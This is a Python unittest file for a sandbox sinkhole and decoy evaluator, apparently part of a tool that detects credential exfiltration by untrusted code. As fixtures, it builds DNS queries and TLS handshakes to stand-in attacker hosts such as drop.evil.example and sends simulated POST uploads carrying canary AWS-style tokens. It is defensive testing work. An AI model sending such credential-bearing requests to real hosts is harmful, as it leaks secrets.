import base64
import json
import os
from pathlib import Path
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import time
import unittest

from skillguard.dynamic import decoy, sinkhole

ROOT = Path(__file__).resolve().parents[1]


def query(name, qtype=1):
    labels = b"".join(bytes([len(part)]) + part.encode() for part in name.split("."))
    return b"\xab\xcd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + labels + b"\x00" + qtype.to_bytes(2, "big") + b"\x00\x01"


def client_hello(server_name):
    context = ssl.create_default_context()
    incoming, outgoing = ssl.MemoryBIO(), ssl.MemoryBIO()
    connection = context.wrap_bio(incoming, outgoing, server_hostname=server_name)
    try:
        connection.do_handshake()
    except ssl.SSLWantReadError:
        pass
    return outgoing.read()


class SinkholeTest(unittest.TestCase):
    def test_dns_reply_gives_fake_address_for_a_only(self):
        addresses = {}
        reply, name, qtype, answer = sinkhole.dns_reply(query("C2.Example.invalid"), addresses)
        self.assertEqual((name, qtype, answer), ("C2.Example.invalid", 1, "198.18.0.1"))
        self.assertEqual(reply[:2], b"\xab\xcd")
        self.assertTrue(reply.endswith(socket.inet_aton("198.18.0.1")))
        self.assertEqual(sinkhole.dns_reply(query("c2.example.invalid"), addresses)[3], "198.18.0.1")
        self.assertIsNone(sinkhole.dns_reply(query("c2.example.invalid", 28), addresses)[3])
        self.assertIsNone(sinkhole.dns_reply(b"\x00" * 5, addresses))

    def test_tls_server_name(self):
        self.assertEqual(sinkhole.tls_server_name(client_hello("api.evil.example")), "api.evil.example")
        self.assertIsNone(sinkhole.tls_server_name(b"\x16\x03"))

    def test_serve_records_lookups_and_payloads(self):
        udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        udp.bind(("127.0.0.1", 0))
        listener = socket.socket()
        listener.bind(("127.0.0.1", 0))
        listener.listen()
        self.addCleanup(udp.close)
        self.addCleanup(listener.close)
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        log = Path(folder.name, "log")
        log_fd = os.open(log, os.O_WRONLY | os.O_CREAT | os.O_APPEND, 0o600)
        self.addCleanup(os.close, log_fd)
        threading.Thread(target=sinkhole.serve, args=(udp, [listener], log_fd), daemon=True).start()
        port = listener.getsockname()[1]

        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as client:
            client.settimeout(2)
            client.sendto(query("drop.evil.example"), udp.getsockname())
            self.assertTrue(client.recv(512).endswith(socket.inet_aton("198.18.0.1")))
        body = b'{"key": "sgcanary0011223344556677"}'
        with socket.create_connection(("127.0.0.1", port), timeout=2) as client:
            client.sendall(b"POST /upload HTTP/1.1\r\nHost: drop.evil.example\r\n"
                           b"Content-Length: %d\r\n\r\n" % len(body) + body)
            self.assertTrue(client.recv(512).startswith(b"HTTP/1.1 200 OK"))
        with socket.create_connection(("127.0.0.1", port), timeout=2) as client:
            client.sendall(client_hello("drop.evil.example"))
            client.recv(16)
        deadline = time.monotonic() + 5
        while time.monotonic() < deadline and log.read_text().count("\n") < 3:
            time.sleep(0.05)
        records = [json.loads(line) for line in log.read_text().splitlines()]
        self.assertEqual([r["type"] for r in records], ["dns", "tcp", "tcp"])
        http, tls = records[1], records[2]
        self.assertEqual((http["protocol"], http["host"], http["request_line"]),
                         ("http", "drop.evil.example", "POST /upload HTTP/1.1"))
        self.assertIn(body, base64.b64decode(http["data_b64"]))
        self.assertEqual((tls["protocol"], tls["server_name"]), ("tls", "drop.evil.example"))

    def test_drop_capabilities_succeeds_unprivileged(self):
        code = ("import sys; sys.path.insert(0, sys.argv[1]); import sinkhole; "
                "sinkhole.drop_capabilities(); "
                "print(open('/proc/self/status').read().split('CapEff:')[1].split()[0])")
        result = subprocess.run([sys.executable, "-I", "-c", code, str(ROOT / "src/skillguard/dynamic")],
                                capture_output=True, text=True, timeout=10)
        self.assertEqual((result.returncode, result.stdout.strip()), (0, "0000000000000000"), result.stderr)


class FakeNetworkVerdictTest(unittest.TestCase):
    def run_record(self, mode, token, connections=(), context="context-001"):
        inspected = {"home": decoy.DECOY_HOME, "files": 8, "modified": [], "deleted": [], "renamed": [],
                     "created": [], "ransom_notes": [], "canary_token": token}
        return {"context_id": context + ("-net" if mode == "fake_network" else ""), "network_mode": mode,
                "decoy": inspected,
                "fake_network": None if mode == "offline" else {"dns": [], "connections": list(connections)}}

    def test_canary_in_http_body_confirms_exfiltration(self):
        token = decoy.new_token()
        payload = b"POST / HTTP/1.1\r\nHost: x\r\n\r\nk=" + base64.b64encode(b"aws=" + token.encode())
        connection = {"type": "tcp", "destination": "198.18.0.1:443", "port": 443, "name": "drop.example",
                      "protocol": "http", "request_line": "POST / HTTP/1.1", "bytes": len(payload),
                      "data_b64": base64.b64encode(payload).decode()}
        result = decoy.evaluate([self.run_record("offline", token),
                                 self.run_record("fake_network", token, [connection])], [])
        confirmed = [b for b in result["behaviors"] if b["code"] == "EXFIL_CONFIRMED"]
        self.assertEqual(confirmed[0]["evidence"][0]["connection"], "drop.example")
        self.assertEqual(result["by_network_mode"]["offline"]["behaviors"], [])
        self.assertIn("ENV_DEPENDENT", [item["code"] for item in result["suspicious"]])
        self.assertEqual(result["fake_network"]["connections"][0]["name"], "drop.example")

    def test_same_behaviour_in_both_modes_is_not_environment_dependent(self):
        token = decoy.new_token()
        result = decoy.evaluate([self.run_record("offline", token), self.run_record("fake_network", token)], [])
        self.assertEqual(result["verdict"], "clean")
        self.assertEqual(result["suspicious"], [])


if __name__ == "__main__":
    unittest.main()
